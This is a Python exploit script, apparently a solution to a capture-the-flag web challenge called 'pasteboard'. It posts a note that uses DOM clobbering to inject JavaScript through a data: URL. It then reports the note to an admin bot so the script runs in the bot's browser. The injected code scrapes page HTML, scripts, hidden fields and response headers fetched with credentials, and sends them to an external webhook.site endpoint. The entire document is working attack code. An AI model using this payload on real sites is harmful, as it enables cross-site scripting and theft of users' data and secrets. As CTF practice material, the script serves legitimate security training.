#!/usr/bin/env python3
import requests
import urllib.parse

TARGET = "https://pasteboard-5e194e675923a135.chals.uoftctf.org"
WEBHOOK = "https://webhook.site/3bf4943a-e91d-436e-85d3-3a1d6e42778d"

# Deep DOM search for flag
js = f'''
(async()=>{{
const W="{WEBHOOK}";
// Search entire document for flag pattern
const html=document.documentElement.outerHTML;
const matches=html.match(/uoftctf\\{{[^}}]+\\}}/g);
if(matches){{
fetch(W+"?foundflag="+encodeURIComponent(matches.join(",")));
}}

// Search all scripts
const scripts=[...document.scripts].map(s=>s.src||s.textContent.substring(0,200));
fetch(W+"?scripts="+encodeURIComponent(JSON.stringify(scripts)));

// Check template element
const t=document.getElementById("rawMsg");
if(t)fetch(W+"?template="+encodeURIComponent(t.innerHTML));

// Check for any hidden elements
const hidden=[...document.querySelectorAll("[hidden],input[type=hidden],.hidden")].map(e=>e.outerHTML);
fetch(W+"?hidden="+encodeURIComponent(JSON.stringify(hidden)));

// Check response headers via new request
try{{
const r=await fetch(location.href,{{credentials:"include"}});
const h=Object.fromEntries(r.headers.entries());
fetch(W+"?headers="+encodeURIComponent(JSON.stringify(h)));

// Check if flag in X-Flag header or similar
const allHeaders=JSON.stringify(h);
if(allHeaders.includes("uoftctf"))fetch(W+"?flagheader="+encodeURIComponent(allHeaders));
}}catch(e){{}}
}})();'''

encoded_js = urllib.parse.quote(js, safe='')
payload = f'<form id="renderConfig"><input name="mode" value="x"></form><form id="errorReporter"><input name="path" value="data:text/javascript,{encoded_js}"></form>'

resp = requests.post(f"{TARGET}/note/new", data={"title":"dom","body":payload}, allow_redirects=False)
note_path = resp.headers.get('Location')
print(f"Note: {note_path}")
resp = requests.post(f"{TARGET}/report", data={"url":f"http://127.0.0.1:5000{note_path}"})
print(f"Submitted: {resp.status_code}")
